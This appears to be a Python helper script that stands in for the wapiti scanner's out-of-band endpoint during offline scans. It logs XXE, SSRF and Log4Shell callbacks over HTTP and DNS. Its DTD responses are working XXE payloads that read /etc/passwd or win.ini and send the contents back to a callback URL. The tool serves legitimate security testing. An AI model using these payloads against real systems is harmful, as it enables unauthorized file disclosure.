"""A stand-in for wapiti's out-of-band endpoint (wapiti3.ovh), for scans on a machine that cannot reach it.

usage: python oob_endpoint.py <http port> <listen address> <log file> <address the app uses, e.g. http://127.0.0.1:8790/>
then: wapiti ... -m xxe,ssrf,log4shell --external-endpoint <that address> --internal-endpoint <that address>
      --dns-endpoint <listen address>
Start the app with HTTPS_PROXY and HTTP_PROXY set to this server as well: every outbound request it makes is then
recorded (and refused), whatever its destination. The DNS server listens on port 53 (needs root or the capability).
Needs dnspython (wapiti installs it). See docs/security-scans.md.

HTTP: /dtd/<session>/<path_id>/<hex>/<name>.dtd and /xoxo/... (XXE), /ssrf/<session>/<path_id>/<hex>/ (SSRF),
get_xxe.php and get_ssrf.php answer what was recorded, in the format wapiti reads.
DNS (UDP): <uuid>.l is recorded (Log4Shell lookups), <uuid>.c TXT answers "true" when that uuid was looked up.
Every request is also written to hits.jsonl, so anything the target sent is on record.
"""
import json
import socketserver
import sys
import threading
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlsplit

import dns.message
import dns.rcode
import dns.rdatatype
import dns.rrset

HTTP_PORT, DNS_HOST, LOG = int(sys.argv[1]), sys.argv[2], sys.argv[3]  # DNS_HOST: both servers listen there
BASE = sys.argv[4]  # the address the target uses, for the DTD's callback
xxe, ssrf, looked_up = {}, {}, set()
lock = threading.Lock()


def log(kind, **data):
    with lock, open(LOG, "a", encoding="utf-8") as f:
        f.write(json.dumps({"kind": kind, "at": datetime.now(timezone.utc).isoformat(), **data}) + "\n")


class Handler(BaseHTTPRequestHandler):
    def _any(self):
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length) if length else b""
        url = urlsplit(self.path)
        parts = url.path.strip("/").split("/")
        ip = self.client_address[0]
        now = datetime.now(timezone.utc).isoformat()
        if url.path.endswith("get_xxe.php") or url.path.endswith("get_ssrf.php"):
            sid = (parse_qs(url.query).get("session_id") or [""])[0]
            store = xxe if "xxe" in url.path else ssrf
            with lock:
                answer = store.get(sid, {})
            log("poll", path=self.path, answer=answer)
            return self._send(200, json.dumps(answer), "application/json")
        log("hit", method=self.command, path=self.path, ip=ip, size=len(body), headers=dict(self.headers))
        if parts[0] == "dtd" and len(parts) == 5:
            sid, pid, hexp, name = parts[1], parts[2], parts[3], parts[4][:-4]
            with lock:
                xxe.setdefault(sid, {}).setdefault(pid, {}).setdefault(hexp, []).append(
                    {"url": BASE + self.path, "date": now, "ip": ip, "size": "", "payload": name})
            back = f"{BASE}xoxo/{sid}/{pid}/{hexp}/{name}"
            file = "file:///c:/windows/win.ini" if "win" in name else "file:///etc/passwd"
            if name.startswith("java"):
                dtd = f'<!ENTITY % payl SYSTEM "{file}">\n<!ENTITY % intern "<!ENTITY trick SYSTEM \'{back}?%payl;\'>">\n%intern;'
            else:
                dtd = f'<!ENTITY % payl SYSTEM "{file}">\n<!ENTITY % intern "<!ENTITY &#37; trick SYSTEM \'{back}?%payl;\'>">'
            return self._send(200, dtd, "application/xml-dtd")
        if parts[0] == "xoxo" and len(parts) == 5:
            sid, pid, hexp, name = parts[1:5]
            with lock:
                xxe.setdefault(sid, {}).setdefault(pid, {}).setdefault(hexp, []).append(
                    {"url": BASE + self.path, "date": now, "ip": ip, "size": len(url.query) + len(body), "payload": name})
        elif parts[0] == "ssrf" and len(parts) >= 4:
            sid, pid, hexp = parts[1:4]
            with lock:
                ssrf.setdefault(sid, {}).setdefault(pid, {}).setdefault(hexp, []).append(
                    {"url": BASE + self.path, "date": now, "ip": ip, "method": self.command, "size": len(body)})
        return self._send(200, "ok", "text/plain")

    do_GET = do_POST = do_PUT = do_HEAD = do_OPTIONS = do_DELETE = _any

    def do_CONNECT(self):  # the app's proxy for this run: every outbound HTTPS request is recorded and refused
        log("connect", target=self.path, ip=self.client_address[0], headers=dict(self.headers))
        self._send(403, "recorded and refused", "text/plain")

    def _send(self, code, text, kind):
        data = text.encode()
        self.send_response(code)
        self.send_header("Content-Type", kind)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(data)

    def log_message(self, *args):
        pass


class DNSHandler(socketserver.BaseRequestHandler):
    def handle(self):
        data, sock = self.request
        try:
            query = dns.message.from_wire(data)
        except Exception as error:  # noqa: BLE001
            log("dns-bad", ip=self.client_address[0], error=str(error))
            return
        reply = dns.message.make_response(query)
        for question in query.question:
            name = question.name.to_text().rstrip(".")
            label, _, rest = name.partition(".")
            if name.endswith(".l") or rest == "l":
                looked_up.add(label)
                log("dns-lookup", name=name, ip=self.client_address[0])
            elif rest == "c" and question.rdtype == dns.rdatatype.TXT:
                found = "true" if label in looked_up else "false"
                log("dns-check", name=name, answer=found)
                reply.answer.append(dns.rrset.from_text(question.name, 0, "IN", "TXT", f'"{found}"'))
                continue
            else:
                log("dns-other", name=name, ip=self.client_address[0])
            reply.set_rcode(dns.rcode.NXDOMAIN)
        sock.sendto(reply.to_wire(), self.client_address)


if __name__ == "__main__":
    dns_server = socketserver.ThreadingUDPServer((DNS_HOST, 53), DNSHandler)
    threading.Thread(target=dns_server.serve_forever, daemon=True).start()
    log("start", http=HTTP_PORT, dns=DNS_HOST)
    ThreadingHTTPServer((DNS_HOST, HTTP_PORT), Handler).serve_forever()
